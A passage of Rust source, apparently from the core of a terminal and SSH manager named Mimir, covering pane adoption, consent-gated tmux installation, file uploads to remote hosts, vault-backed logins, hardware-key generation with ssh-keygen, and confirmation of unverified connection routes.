    /// other pane of that host has it.
    fn session_mark(&mut self, pane: PaneId, mark: PaneMark) {
        let Some(host) = self.pane_hosts.get(&pane) else {
            return;
        };
        let profile = host.profile_id().to_owned();
        let taken = self.pane_marks.iter().any(|(other, known)| {
            *other != pane
                && *known == mark
                && self
                    .pane_hosts
                    .get(other)
                    .is_some_and(|host| host.profile_id() == profile)
        });
        if !taken {
            self.pane_marks.insert(pane, mark);
        }
    }

    /// Gives a program that a host started a pane of its own.
    /// `clipboard_write` lets the program put text into the clipboard
    /// (OSC 52); only the SSH profile of the pane can say so.
    fn adopt(&mut self, opened: Session, columns: u16, rows: u16, clipboard_write: bool) -> PaneId {
        let process = opened.process();
        let (backend, backend_events) = opened.into_parts();
        let options = TerminalOptions {
            scrollback: self.options.scrollback,
            clipboard_write,
        };
        let mut terminal = Terminal::with_options(columns.into(), rows.into(), options);
        // The pane enters a session a pane ran isolated in
        // (`crate::isolated_panes`). On this machine it is in the session
        // from its first byte: its terminal begins closed, and the picture
        // tmux rebuilds in it is closed with its end. On a host the pane
        // logs in first: it closes when it hears that it is in its session
        // (`PtyEvent::Kept`), whether or not the host said that the
        // session was there before.
        let marked = self.begins_closed.take();
        let in_session = backend.in_tmux();
        if marked.is_some() && in_session {
            terminal.close_to_clients();
        }
        let begins_isolated = std::mem::take(&mut self.begins_isolated);
        let is_unproven = std::mem::take(&mut self.begins_unproven);
        let pane = PaneId(self.numbers.give());
        let handle = pane::start(
            pane,
            terminal,
            backend,
            backend_events,
            self.events.clone(),
            clipboard_write,
            pane::Begins {
                isolated: begins_isolated,
                closed: marked,
            },
        );
        // The core itself began it isolated: whatever the window knows of
        // the pane when it says so, this is no isolation "until the pane
        // is placed".
        if begins_isolated {
            self.isolated_panes.carried(pane.0, is_unproven);
        }
        if marked.is_some() && !std::mem::take(&mut self.enters_new) {
            self.isolated_panes.entered(pane.0);
        }
        self.panes.insert(pane, handle);
        if let Some(process) = process {
            self.processes.insert(pane, process);
        }
        pane
    }

    /// The host of a pane on a host whose profile asks for sessions: the
    /// only panes tmux is offered for. Anything else is refused.
    fn tmux_host(&self, pane: PaneId) -> Result<Arc<SshHost>, Response> {
        if !self.panes.contains_key(&pane) {
            return Err(unknown(pane));
        }
        let Some(host) = self.pane_hosts.get(&pane) else {
            return Err(error(
                ErrorCode::Invalid,
                "the pane is on this machine: Mimir installs tmux only on a host",
            ));
        };
        let wants_session = self
            .ssh_hosts
            .get(host.profile_id())
            .is_some_and(|(profile, _)| profile.tmux);
        if !wants_session {
            return Err(error(
                ErrorCode::Invalid,
                "the profile of the pane asks for no session",
            ));
        }
        Ok(Arc::clone(host))
    }

    /// Says what Mimir can offer for the host of a pane that keeps no
    /// session. The host is asked beside the sessions, away from the core.
    fn offer_tmux(&self, pane: PaneId, reply: oneshot::Sender<Response>) {
        let host = match self.tmux_host(pane) {
            Ok(host) => host,
            Err(refused) => {
                let _ = reply.send(refused);
                return;
            }
        };
        tokio::spawn(async move {
            let response = match tmux_offer::ask(host.as_ref()).await {
                Ok(offer) => Response::TmuxOffer { offer },
                Err(failure) => error(ErrorCode::Unavailable, failure.to_string()),
            };
            let _ = reply.send(response);
        });
    }

    /// Carries out the user's yes to the offer for a pane, this one time:
    /// asks the host again (no copy of the offer is trusted), and types the
    /// command of the table and Enter into the pane while its shell waits
    /// at its prompt. Whatever `sudo` or the package manager asks is asked
    /// in the pane; Mimir gives no password. Nothing is remembered.
    fn install_tmux(&self, pane: PaneId, reply: oneshot::Sender<Response>) {
        let host = match self.tmux_host(pane) {
            Ok(host) => host,
            Err(refused) => {
                let _ = reply.send(refused);
                return;
            }
        };
        let root = self.agent_root(pane).map(|(_, root)| root);
        let back = self.back.clone();
        tokio::spawn(async move {
            let offer = match tmux_offer::ask(host.as_ref()).await {
                Ok(Some(offer)) => offer,
                // A pane in a session is on a host whose tmux keeps them.
                Ok(None) => {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "the host has tmux 3.2 or newer, or did not say what it has: nothing to install",
                    ));
                    return;
                }
                Err(failure) => {
                    let _ = reply.send(error(ErrorCode::Unavailable, failure.to_string()));
                    return;
                }
            };
            let Some(bytes) = tmux_offer::typed(&offer) else {
                let _ = reply.send(error(
                    ErrorCode::Unavailable,
                    "Mimir knows no command to install tmux on this host: install tmux 3.2 or newer there as root",
                ));
                return;
            };
            // Nothing is typed into a program that is not the shell at its
            // prompt: an editor or an agent would take the command for
            // text. A host that cannot say counts as no.
            let waits = match root {
                Some(root) => match agent::shell_waits(host.as_ref(), root).await {
                    Response::ShellWaits { waits } => waits,
                    _ => None,
                },
                None => None,
            };
            match waits {
                Some(true) => {}
                Some(false) => {
                    let _ = reply.send(error(
                        ErrorCode::Unavailable,
                        "the shell of the pane does not wait at its prompt: nothing was typed",
                    ));
                    return;
                }
                None => {
                    let _ = reply.send(error(
                        ErrorCode::Unavailable,
                        "whether the shell of the pane waits at its prompt cannot be told: nothing was typed",
                    ));
                    return;
                }
            }
            let Some(back) = back.upgrade() else {
                let _ = reply.send(stopped());
                return;
            };
            let (typed, done) = oneshot::channel();
            let input = Request::Input { pane, bytes };
            // The user's yes types it now: one piece nobody typed key by
            // key. If the pane has no room for it, no line is left with a
            // hole and nobody is held out; the answer says so, and the
            // window shows it in the pane (finding C8 of the review of 24
            // December 2026).
            let stamp = Stamp::now(InputSource::OnBehalf);
            let typing = back.send(Envelope::Request(input, stamp, typed));
            if typing.await.is_err() {
                let _ = reply.send(stopped());
                return;
            }
            let _ = reply.send(done.await.unwrap_or_else(|_| stopped()));
        });
    }

    /// Puts a file or a picture on the host of a pane and types its path
    /// into the pane. The upload goes over the connection the pane has;
    /// the core does not wait for it.
    fn upload_to_pane(
        &mut self,
        pane: PaneId,
        source: UploadSource,
        reply: oneshot::Sender<Response>,
    ) {
        if !self.panes.contains_key(&pane) {
            let _ = reply.send(unknown(pane));
            return;
        }
        let Some(host) = self.pane_hosts.get(&pane).cloned() else {
            let _ = reply.send(error(
                ErrorCode::Invalid,
                "the pane is on this machine: there is no host to put a file on",
            ));
            return;
        };
        // The name on the host is Mimir's: when, a random part so that no
        // name is guessed or met twice, and what kind of file it is.
        let name = match upload_name(&source) {
            Ok(name) => name,
            Err(response) => {
                let _ = reply.send(response);
                return;
            }
        };
        let back = self.back.clone();
        tokio::spawn(async move {
            let content = match source {
                UploadSource::Image { bytes, .. } => bytes,
                UploadSource::File { path } => match read_upload(&path).await {
                    Ok(content) => content,
                    Err(response) => {
                        let _ = reply.send(response);
                        return;
                    }
                },
            };
            let to = format!("{}/{name}", upload_directory());
            let path = match host.put(content, &to).await {
                Ok(path) => path,
                Err(HostError::Invalid(message)) => {
                    let _ = reply.send(error(ErrorCode::Invalid, message));
                    return;
                }
                Err(failure) => {
                    let _ = reply.send(error(ErrorCode::Unavailable, failure.to_string()));
                    return;
                }
            };
            // What the host says of the path is data and would be typed: a
            // carriage return in it would be Enter. Only Mimir's own name
            // below a directory without anything unseen is taken.
            let Some(path) = uploaded_path(&path, &to) else {
                let _ = reply.send(error(
                    ErrorCode::UploadPathRefused,
                    "the file is on the host, but the path the host named for it is none \
                     Mimir types into a pane",
                ));
                return;
            };
            // Old uploads go while the connection is there anyway. If that
            // fails, the upload has still happened.
            let _ = host.sweep_uploads().await;
            // The path is typed into the pane as one word for a shell,
            // without Enter: the user sends it.
            let (Ok(word), Some(back)) = (quoted(&path), back.upgrade()) else {
                let _ = reply.send(Response::Uploaded { path });
                return;
            };
            let (typed, done) = oneshot::channel();
            let paste = Request::Paste {
                pane,
                text: word,
                // It is one line; were it not, nothing would be typed.
                confirmed: false,
            };
            let stamp = Stamp::now(InputSource::OnBehalf);
            let typing = back.send(Envelope::Request(paste, stamp, typed));
            let typed = match typing.await {
                Ok(()) => done.await.ok(),
                Err(_) => None,
            };
            // The answer of the typing is not dropped: `Uploaded` says that
            // the path stands in the pane. Where the pane took no input the
            // file is on the host all the same, and the window says both
            // (finding C8 of the review of 24 December 2026).
            let answer = match typed {
                Some(Response::Error {
                    code: ErrorCode::Busy,
                    ..
                }) => upload_not_typed(&path),
                _ => Response::Uploaded { path },
            };
            let _ = reply.send(answer);
        });
    }

    /// What the login to the host of this profile needs for the password
    /// helper: only with the helper's socket, and with the one source of
    /// secrets the profile names (the vault where it names none). A source
    /// this run does not have gets no stand-in: `ssh` asks in the pane.
    ///
    /// The profile is the one a use reads (`Profiles::get`): where its
    /// seal does not count it names no source, so the vault, and a secret
    /// in the keyring is not looked for on the word of an entry nobody
    /// vouches for.
    fn login_plan(&self, host: &SshHost) -> Option<LoginPlan> {
        let server = self.askpass.clone()?;
        let (profile, _) = self.ssh_hosts.get(host.profile_id())?;
        let source = self.sources.named(profile.secret_source.as_deref()).ok()?;
        let elsewhere = (source.name() != crate::secrets::VAULT).then(|| Arc::clone(&source));
        let vouch = self.profile_vouches.get(&profile.id).cloned();
        Some(LoginPlan {
            server,
            source,
            elsewhere,
            profile: profile.id.clone(),
            home: self.options.home.clone(),
            vouch,
        })
    }

    /// What the login to the host of this profile needs if the profile
    /// logs in with an SSH key of Mimir's (`crate::key_login`): the store
    /// of the keys, the vault, the directory of the short-lived files and
    /// the log of the logins. What is missing of them is said when the
    /// login is made; nothing falls back to another way.
    fn key_plan(&self, host: &SshHost, pane: PaneId) -> Option<KeyLogin> {
        let (profile, _) = self.ssh_hosts.get(host.profile_id())?;
        let places = KeyPlaces {
            store: self.data_store.clone(),
            vault: self.vault.clone(),
            runtime: self.ssh_key_runtime.clone(),
            log: self.askpass.as_ref().map(|server| server.log()),
            events: self.events.clone(),
            patience: self
                .askpass
                .as_ref()
                .map_or(crate::askpass::UNLOCK_PATIENCE, |server| server.patience()),
            vouch: self.profile_vouches.get(&profile.id).cloned(),
        };
        KeyLogin::new(&profile.id, pane, &profile.login, places)
    }

    /// What a login with a chosen key of this pane does where the user's
    /// settings would offer other keys too: the answer given this one time,
    /// else the one kept with the profile (`docs/SPEC.md`, "Nur der
    /// gewählte Schlüssel").
    fn keys_way(
        &self,
        host: &SshHost,
        pane: PaneId,
        once: Option<mimir_proto::ssh::OtherKeysAnswer>,
    ) -> crate::ssh::KeysWay {
        let kept = self
            .ssh_hosts
            .get(host.profile_id())
            .and_then(|(profile, _)| profile.other_keys);
        crate::ssh::KeysWay {
            answer: once.or(kept),
            runtime: self.ssh_key_runtime.clone(),
            home: self.options.home.clone(),
            key_place: self.askpass.as_ref().map(|server| server.key_place()),
            record: self.key_log().map(|log| {
                Arc::new(crate::ssh::AcceptedRecord {
                    log,
                    profile: host.profile_id().to_owned(),
                    pane,
                })
            }),
        }
    }

    /// Why the vault is not ended in this run (deleted, or said to be
    /// gone), if it is not: the data directory does not open. Ending a
    /// vault puts every entry that grants a right aside, to wait for the
    /// user's word (`Seals::before_end`, `note_end`, `end_with`), and that
    /// is written into the store. Without the store nothing was put aside
    /// (finding SO-8 of the review of 25 December 2026: an unusable place
    /// was taken for "no place" here), and after the mend the entries
    /// would have stood there with no vault, counting as stored, planted
    /// ones among them. So the vault stays until the directory is mended.
    fn vault_end_refused(&self) -> Option<Response> {
        self.data_place.unusable().map(|_| {
            error(
                ErrorCode::Unavailable,
                "the data directory cannot be used: mend it and start Mimir again before the \
                 vault is deleted or said to be gone, or the entries that give rights could \
                 not be put aside",
            )
        })
    }

    /// The log of the logins, where the SSH keys of Mimir are written
    /// down; only where the core serves the password helper.
    fn key_log(&self) -> Option<Arc<AuditLog>> {
        self.askpass.as_ref().map(|server| server.log())
    }

    /// The log for the user's yes to a way no seal vouches for: that of the
    /// logins, and the one of the hooks in a run that serves no password
    /// helper (its memory is not protected). `None` where neither can be
    /// written: then no yes holds.
    fn way_log(&self) -> Option<Arc<AuditLog>> {
        self.key_log().or_else(|| self.core_log.log())
    }

    /// Makes a key on the hardware key: OpenSSH's `ssh-keygen` runs in a
    /// new pane on this machine, where it asks for touch and PIN itself;
    /// Mimir never sees the PIN. When it has ended, what it left is kept
    /// (the handle in the vault, the public key as an entry) and the window
    /// hears what came of it (`Event::SshKeyMade`). Whether the hardware
    /// key refused `verify-required` is read from what `ssh-keygen` wrote
    /// into the pane, only compared with fixed words
    /// (`crate::ssh_keys::keygen_failure`), never passed on.
    fn make_hardware_key(
        &mut self,
        name: &str,
        verify_required: bool,
        columns: u16,
        rows: u16,
        reply: oneshot::Sender<Response>,
    ) {
        // `ssh-keygen` is a program like any other: started away from this
        // task, and its pane adopted when it runs ([`start`]).
        match self.hardware_key_start(name, verify_required, columns, rows) {
            // A program in a terminal of its own: no session to keep.
            Ok((open, after)) => self.starter.start(false, None, open, after, reply),
            Err(refused) => {
                let _ = reply.send(refused);
            }
        }
    }

    /// What starts `ssh-keygen` for a key on the hardware key, and what
    /// follows once it runs; or why nothing is started.
    fn hardware_key_start(
        &mut self,
        name: &str,
        verify_required: bool,
        columns: u16,
        rows: u16,
    ) -> Result<(start::Open, start::After), Response> {
        check_size(columns, rows)?;
        let Some(runtime) = self.ssh_key_runtime.clone() else {
            return Err(error(
                ErrorCode::Unavailable,
                "the core was started without a place for the files of SSH keys",
            ));
        };
        let Some(store) = self.data_store.clone() else {
            return Err(no_data());
        };
        let Some(vault) = self.vault.clone() else {
            return Err(no_vault());
        };
        let Some(log) = self.key_log() else {
            return Err(no_key_log());
        };
        // A key that is not resident takes no place on the stick, but its
        // handle has to be kept: asked before the user touches anything.
        if vault.state() != VaultState::Unlocked {
            return Err(vault_refusal(SecretError::Locked));
        }
        let keygen = match HardwareKeygen::prepare(&runtime, name, verify_required) {
            Ok(keygen) => keygen,
            Err(failure) => return Err(ssh_key_refusal(failure)),
        };
        // Every word is Mimir's own: the comment is cleaned, the path is
        // one `ssh` takes as it is.
        let program = self.options.ssh_keygen.to_str().map(str::to_owned);
        let arguments: Option<Vec<String>> = keygen
            .arguments()
            .into_iter()
            .map(|word| word.into_string().ok())
            .collect();
        let (Some(program), Some(arguments)) = (program, arguments) else {
            return Err(error(
                ErrorCode::Invalid,
                "the words for ssh-keygen are not text",
            ));
        };
        let spec = SessionSpec {
            session: None,
            command: Some(std::iter::once(program).chain(arguments).collect()),
            directory: None,
            size: PtySize { columns, rows },
            scrollback: self.options.scrollback,
            isolated: false,
        };
        let host = Arc::clone(&self.host);
        let open: start::Open = Box::new(move || host.open(spec));
        let after: start::After = Box::new(
            move |state: &mut State,
                  opened: Result<Session, HostError>,
                  _: Option<entered::Arrived>| {
                let opened = match opened {
                    Ok(opened) => opened,
                    Err(HostError::Spawn(message)) => return error(ErrorCode::Spawn, message),
                    Err(refused) => return error(ErrorCode::Invalid, refused.to_string()),
                };
                let (backend, from_keygen) = opened.into_parts();
                let (to_pane, from_watch) = mpsc::channel(STAGE_QUEUE);
                let pane = state.adopt(Session::new(backend, from_watch), columns, rows, false);
                let watched = KeygenWatched {
                    pane,
                    keygen,
                    verify_required,
                    store,
                    vault,
                    log,
                    seals: state.profiles.seals().clone(),
                    events: state.events.clone(),
                };
                tokio::spawn(watch_keygen(watched, from_keygen, to_pane));
                Response::PaneOpened { pane }
            },
        );
        Ok((open, after))
    }
}

/// What the watch over a run of `ssh-keygen` needs to keep what it made.
struct KeygenWatched {
    pane: PaneId,
    keygen: HardwareKeygen,
    verify_required: bool,
    store: Arc<crate::store::Store>,
    vault: Arc<Vault>,
    log: Arc<AuditLog>,
    seals: crate::seal::Seals,
    events: mpsc::Sender<Event>,
}

/// Passes what `ssh-keygen` writes on to its pane and, at its end, keeps
/// the key it made and tells the window what came of it.
async fn watch_keygen(
    watched: KeygenWatched,
    mut from_keygen: mpsc::Receiver<PtyEvent>,
    to_pane: mpsc::Sender<PtyEvent>,
) {
    let KeygenWatched {
        pane,
        keygen,
        verify_required,
        store,
        vault,
        log,
        seals,
        events,
    } = watched;
    // The end of what ssh-keygen wrote, to tell a refused
    // `verify-required` from any other failure.
    let mut said: Vec<u8> = Vec::new();
    while let Some(event) = from_keygen.recv().await {
        let exit = match &event {
            PtyEvent::Output(bytes) => {
                said.extend_from_slice(bytes);
                let most = crate::connect_failure::MAX_READ;
                if said.len() > most {
                    said.drain(..said.len() - most);
                }
                None
            }
            PtyEvent::Exited(exit) => Some(*exit),
            _ => None,
        };
        let Some(exit) = exit else {
            if to_pane.send(event).await.is_err() {
                // The pane is gone; the run of ssh-keygen with it.
                return;
            }
            continue;
        };
        let outcome = if exit == Exit::Code(0) {
            tokio::task::spawn_blocking(move || {
                keep_hardware_key(keygen, &store, &vault, &log, &seals)
            })
            .await
            .unwrap_or(SshKeygenOutcome::Failed)
        } else {
            drop(keygen);
            match crate::ssh_keys::keygen_failure(verify_required, &said) {
                SshKeyError::VerifyRequiredUnsupported => {
                    SshKeygenOutcome::VerifyRequiredUnsupported
                }
                _ => SshKeygenOutcome::Failed,
            }
        };
        let _ = events.send(Event::SshKeyMade { pane, outcome }).await;
        let _ = to_pane.send(event).await;
        return;
    }
}

impl State {
    /// Reads the profile of a pane on a host from the disk, away from the
    /// core, and takes the request up again when it is there. With
    /// [`Way::Test`] the pane only tests the login
    /// (`Request::TestSshProfile`); with [`Way::ForClient`] it is opened
    /// only with the profile as it reaches AI clients, from one read
    /// ([`Profiles::get_for_client`]).
    #[allow(clippy::too_many_arguments)]
    fn open_ssh_pane(
        &mut self,
        profile: String,
        session: Option<String>,
        columns: u16,
        rows: u16,
        way: Way,
        once: Option<mimir_proto::ssh::OtherKeysAnswer>,
        reply: oneshot::Sender<Response>,
    ) {
        if let Err(response) = check_size(columns, rows) {
            let _ = reply.send(response);
            return;
        }
        let profiles = self.profiles.clone();
        let remembered = self.host_sessions.clone();
        let closed = self.isolated_panes.clone();
        let marks = closed.clone();
        // The connection of the profile, if one stands: tmux there can be
        // asked what it shows under the name of a session to take up.
        let live = self
            .ssh_hosts
            .get(&profile)
            .map(|(_, host)| Arc::clone(host));
        let back = self.back.clone();
        let client = self.options.ssh.clone();
        let asked_client = client.clone();
        let last_ways = self.last_ways.clone();
        let home = self.options.home.clone();
        // Where the text of a file with shell settings is kept.
        let texts = self.sources.named(None).ok();
        tokio::spawn(async move {
            let wanted = session.clone();
            let read = tokio::task::spawn_blocking(move || {
                let profile = match way {
                    Way::ForClient => profiles.get_for_client(&profile)?,
                    Way::Pane | Way::IsolatedPane | Way::Test => profiles.get(&profile)?,
                };
                // The vault is open and its seals are damaged or gone: that
                // does not happen by itself, and nobody can say where the
                // profile led. Nothing connects until the user has made the
                // seals anew and confirmed it.
                if profile.unverified() == Some(Unverified::SealsUnreadable) {
                    return Err(error(ErrorCode::Invalid, crate::profiles::SEALS_UNREADABLE));
                }
                let seen = WaySeen {
                    known_hosts: host_keys::own_file(client.as_ref(), profiles.seals()),
                    last: profile
                        .unverified()
                        .and_then(|_| last_ways.of(&profile.profile().id)),
                    settings: None,
                    // A test of the login starts no shell. A profile whose
                    // seal does not count has no file.
                    own_shell: crate::own_shell::file_of(profile.profile(), home.as_deref())
                        .filter(|_| way != Way::Test)
                        .map(|file| {
                            let mut seen = crate::own_shell::Seen::of(file);
                            let id = &profile.profile().id;
                            let asks = seen.asks(profiles.seals(), id);
                            // A changed file is asked about with what
                            // changed in it.
                            let changed = mimir_proto::ProfileRestriction::ShellSettingsChanged;
                            if let (Some(texts), true) = (&texts, asks == Some(changed)) {
                                seen.compare(profiles.seals(), &**texts, id);
                            }
                            (seen, asks)
                        }),
                };
                // A name is a way into a session only if it can be one of
                // this profile. Whether the session is to be made anew if
                // the host has lost it: only if the core itself remembers
                // it.
                let id = profile.profile().id.clone();
                match &wanted {
                    Some(name)
                        if !host_sessions::belongs(&id, name)
                            || (way == Way::ForClient && remembered.hides(name)) =>
                    {
                        Err(error(
                            ErrorCode::Invalid,
                            "this is no session of this profile",
                        ))
                    }
                    Some(name) => {
                        let known = remembered.knows(&id, name);
                        // Also where the entries cannot be read. And
                        // where the entry of the pane that showed the
                        // session last says that its isolation stood
                        // (`crate::isolated_panes`), read now; beside a
                        // vault, unless this run knows it itself.
                        closed.refresh();
                        let was_isolated = remembered.was_isolated(name)
                            || closed.begins_isolated_on_host(id.as_str(), name);
                        // What one of the two says, and not what follows
                        // where neither proves anything.
                        let is_said = remembered
                            .isolated()
                            .is_some_and(|names| names.contains(name))
                            || closed.says_it_stood(Some(id.as_str()), name, None);
                        Ok((profile, (known, was_isolated, !is_said), seen))
                    }
                    None => Ok((profile, (false, false, false), seen)),
                }
            });
            let (profile, (known, mut was_isolated, is_unproven), mut seen) = match read.await {
                Ok(Ok((profile, was, seen))) => (Box::new(profile), was, seen),
                Ok(Err(response)) => {
                    let _ = reply.send(response);
                    return;
                }
                Err(_) => {
                    let _ = reply.send(error(
                        ErrorCode::Unavailable,
                        "the profile could not be read",
                    ));
                    return;
                }
            };
            // For the question, and for the yes to it: what `ssh` really does
            // on that way.
            if profile.unverified().is_some() {
                seen.settings = settings_of_way(asked_client, profile.profile()).await;
            }
            // A session that is taken up while one of this profile is
            // marked with what tells it from every other: is it that one
            // under another name (finding IK3-1)? Asked of tmux there
            // where a connection stands.
            let mut as_marked = false;
            if let (Some(name), false) = (&session, way == Way::Test) {
                let id = profile.profile().id.clone();
                if marks.asks_first(Some(id.as_str()), name) {
                    let asked = match &live {
                        Some(host) if host.connected().await => Some(closed::list(&**host).await),
                        _ => None,
                    };
                    let other = closed::entered_on_host(&marks, &id, name, known, asked);
                    as_marked = other.is_some();
                    was_isolated |= other == Some(true);
                }
            }
            let size = PtySize { columns, rows };
            // A core that has stopped answers nothing: the reply goes with
            // the message, and the client hears that.
            if let Some(back) = back.upgrade() {
                let _ = back
                    .send(Envelope::OpenOnHost {
                        profile,
                        session: session.map(|name| (name, known)),
                        size,
                        test: way == Way::Test,
                        isolated: way == Way::IsolatedPane,
                        was_isolated,
                        is_unproven,
                        as_marked,
                        once,
                        seen: Box::new(seen),
                        reply,
                    })
                    .await;
            }
        });
    }

    /// Opens a pane with a shell on the host of a profile. The first pane
    /// of a host logs in in its own terminal; the later ones share its
    /// connection. With `test` the pane runs that first step alone and
    /// ends with it; it is not opened if a connection of the profile
    /// stands already (`Response::ConnectionStands`).
    fn open_on_host(
        &mut self,
        used: crate::profiles::ProfileUse,
        taken_up: Option<(String, bool)>,
        size: PtySize,
        test: bool,
        isolated: bool,
        (once, seen): (Option<mimir_proto::ssh::OtherKeysAnswer>, WaySeen),
    ) -> Response {
        let noted = way_to_note(&used, &seen);
        let own_shell = seen.own_shell.as_ref().map(|(seen, _)| seen.clone());
        let (unconfirmed, question) = match self.way_question(&used, seen, &taken_up) {
            Some((said, question)) => (Some(said), Some(question)),
            None => (None, None),
        };
        // A pane that only asks has not been anywhere.
        let noted = question.is_none().then_some(noted);
        let word = LoginWord {
            once,
            unconfirmed,
            own_shell,
        };
        let opened = self.open_on_host_with(used.clone(), taken_up, size, test, isolated, word);
        if let (Response::PaneOpened { pane }, Some(question)) = (&opened, question) {
            self.way_questions.insert(*pane, question);
        }
        if let (Response::PaneOpened { .. }, Some(mut way)) = (&opened, noted) {
            let last_ways = self.last_ways.clone();
            let profile = used.profile().clone();
            let client = self.options.ssh.clone();
            tokio::spawn(async move {
                // Under a valid seal nothing was asked, and nobody waited
                // for this.
                if way.settings.is_none() {
                    way.settings = settings_of_way(client, &profile).await;
                }
                on_disk(move || last_ways.note(&profile.id, way)).await;
            });
        }
        // The pane says that its profile was read restrictively, and why.
        if let (Response::PaneOpened { pane }, Some(why)) = (&opened, used.unverified()) {
            let (pane, events) = (*pane, self.events.clone());
            tokio::spawn(async move {
                let why = why.told();
                let _ = events
                    .send(Event::PaneProfileRestricted { pane, why })
                    .await;
            });
        }
        opened
    }

    /// What the pane has to ask before anything connects, where the seal of
    /// its profile does not count: the way as it was read, for the user to
    /// see. `None` where the seal counts, and where the user said yes to
    /// exactly this way in this run.
    fn way_question(
        &self,
        used: &crate::profiles::ProfileUse,
        WaySeen {
            known_hosts,
            last,
            settings,
            own_shell,
        }: WaySeen,
        taken_up: &Option<(String, bool)>,
    ) -> Option<(mimir_proto::ssh::ConnectFailure, WayQuestion)> {
        use mimir_proto::ssh::{ConnectFailure, LastWay, UnconfirmedWay};

        // The seal of the profile counts first. Where it does, the file it
        // sends to the host may still be another one than the user knows.
        let (own_shell, shell_asks) = own_shell.unzip();
        let shell_asks = shell_asks.flatten();
        let why = match used.unverified() {
            Some(why) => why.told(),
            None => shell_asks?,
        };
        let asks_about_shell = used.unverified().is_none();
        let profile = used.profile();
        let check = known_hosts.0;
        let digest = crate::last_ways::digest_seen(&known_hosts);
        let asked = WayAsked {
            profile: used.vouch().content().clone(),
            known_hosts,
            settings: settings.clone(),
            own_shell: own_shell.clone(),
        };
        if self.confirmed_ways.get(&profile.id) == Some(&asked) {
            return None;
        }
        let (host, jumps) = crate::last_ways::hops_of(profile);
        let way = UnconfirmedWay {
            host,
            jumps,
            why,
            known_hosts: check,
            last: last.map(|last| {
                // The digests, and what each was made with: a Mimir or an
                // `ssh` that was updated since is not the user's settings.
                let compared = settings
                    .as_deref()
                    .zip(last.settings.as_deref())
                    .map(|(now, then)| crate::ssh::settings_compared(now, then));
                LastWay {
                    same_known_hosts: digest.zip(last.known_hosts).map(|(now, then)| now == then),
                    same_settings: compared
                        .map(|compared| compared == crate::ssh::SettingsCompared::Same),
                    settings_made_otherwise: compared
                        == Some(crate::ssh::SettingsCompared::MadeOtherwise),
                    host: last.host,
                    jumps: last.jumps,
                }
            }),
            shell_diff: own_shell
                .as_ref()
                .filter(|_| asks_about_shell)
                .and_then(|seen| seen.difference().cloned()),
            shell_settings: own_shell
                .filter(|_| asks_about_shell)
                .map(|seen| seen.path()),
        };
        let shown = crate::audit::WayDetails {
            host: way.host.clone(),
            jumps: way.jumps.clone(),
            why,
            known_hosts: check,
        };
        let way = Box::new(way);
        let question = WayQuestion {
            profile: profile.id.clone(),
            asked,
            shown,
            asks_about_shell,
            session: taken_up.as_ref().map(|(name, _)| name.clone()),
        };
        Some((ConnectFailure::UnconfirmedWay { way }, question))
    }

    /// [`State::open_on_host`] without the word to the window.
    fn open_on_host_with(
        &mut self,
        used: crate::profiles::ProfileUse,
        taken_up: Option<(String, bool)>,
        size: PtySize,
        test: bool,
        isolated: bool,
        LoginWord {
            once,
            unconfirmed,
            own_shell,
        }: LoginWord,
    ) -> Response {
        // What vouches for the profile when a stored secret is handed out
        // for a login of this host.
        let vouch = used.vouch();
        let profile = used.into_profile();
        self.profile_vouches.insert(profile.id.clone(), vouch);
        let Some(client) = self.options.ssh.clone() else {
            return error(
                ErrorCode::Unavailable,
                "the core was started without a place for SSH connections",
            );
        };
        // The sockets of the connections are for the user alone: whoever
        // could put one there could stand in for a connection. A link,
        // another user's directory or no directory is refused; one that is
        // open to others is closed (finding V5).
        if let Err(failure) = crate::ssh_keys::own_directory(&client.control_directory) {
            return error(
                ErrorCode::Unavailable,
                format!("no place for SSH connections: the directory of their sockets: {failure}"),
            );
        }
        let kept = self
            .ssh_hosts
            .get(&profile.id)
            .filter(|(known, _)| same_way(known, &profile))
            .map(|(_, host)| Arc::clone(host));
        let host = match kept {
            // The switch for the hooks changes nothing of the way to the
            // host: the host stays, and is told.
            Some(host) => {
                if profile.hooks {
                    host.switch_hooks(true);
                } else {
                    stop_hooks(&host);
                }
                host.switch_check(profile.hooks_check);
                host.switch_agents(profile.agents);
                host.switch_mode(profile.hooks_mode, profile.bar_set.clone());
                host.switch_record(profile.records());
                if let Some((known, _)) = self.ssh_hosts.get_mut(&profile.id) {
                    *known = profile;
                }
                host
            }
            None => {
                let host = match SshHost::new(profile.clone(), client) {
                    Ok(host) => Arc::new(host.with_hooks(self.hook_serving.clone())),
                    Err(refused) => return error(ErrorCode::Invalid, refused.to_string()),
                };
                // A profile that has changed gets a connection of its own;
                // the old one is not used for it and ends with its last pane.
                let before = self
                    .ssh_hosts
                    .insert(profile.id.clone(), (profile, Arc::clone(&host)));
                if let Some((_, old)) = before {
                    // What the old host forwarded for the hooks is the new
                    // one's to keep or to end: the socket on the host is
                    // the same for both, and only one may touch it.
                    host.take_hooks_from(&old);
                    // Its port forwards end: nothing listens here for a
                    // connection the user can no longer see.
                    end_forwards(&old);
                    self.retired.now_in_use(&host);
                    self.retired.retire(old);
                } else {
                    self.retired.now_in_use(&host);
                }
                host
            }
        };
        // A test where a connection of the profile, as it is now, stands
        // would test no login: nothing is opened, and the user is told.
        // Only the socket of the connection is looked at, as for the
        // sidebar.
        if test && host.seems_connected() {
            return Response::ConnectionStands {};
        }
        // The host is as the profile on the disk says now: whether agents
        // are looked for on it is what that profile says, and no earlier
        // wish against it stands in the way.
        self.agents_unwanted.remove(host.profile_id());
        let wants_session = self
            .ssh_hosts
            .get(host.profile_id())
            .is_some_and(|(profile, _)| profile.tmux);
        // Whether the host may write to the clipboard, as the profile says
        // when the pane opens.
        let clipboard_write = self
            .ssh_hosts
            .get(host.profile_id())
            .is_some_and(|(profile, _)| profile.clipboard_write);
        // The user's own shell settings, read again from their file when the
        // shell starts and sent only if they are what was looked at.
        let own_settings = own_shell;
        // The mark of the shell of this pane, new for every pane. Without
        // the random source of the system the pane opens without one: its
        // shell cannot be found then, and nothing is ever typed into it.
        let mark = PaneMark::new();
        // A session that is taken up is entered whatever the profile asks
        // for by now: it is there.
        if !test && (wants_session || taken_up.is_some()) {
            // A session that is only named, not remembered, has to be on
            // the host: naming it makes none.
            let must_be_there = matches!(taken_up, Some((_, false)));
            let taken = taken_up.is_some();
            // A new name is the session's for good.
            let session = match taken_up {
                Some((name, _)) => name,
                None => match host_sessions::new_name(host.profile_id()) {
                    Ok(session) => session,
                    Err(failure) => return error(ErrorCode::Unavailable, failure),
                },
            };
            let (staged, stages) = Staged::new(size);
            let (to_pane, from_stages) = mpsc::channel(STAGE_QUEUE);
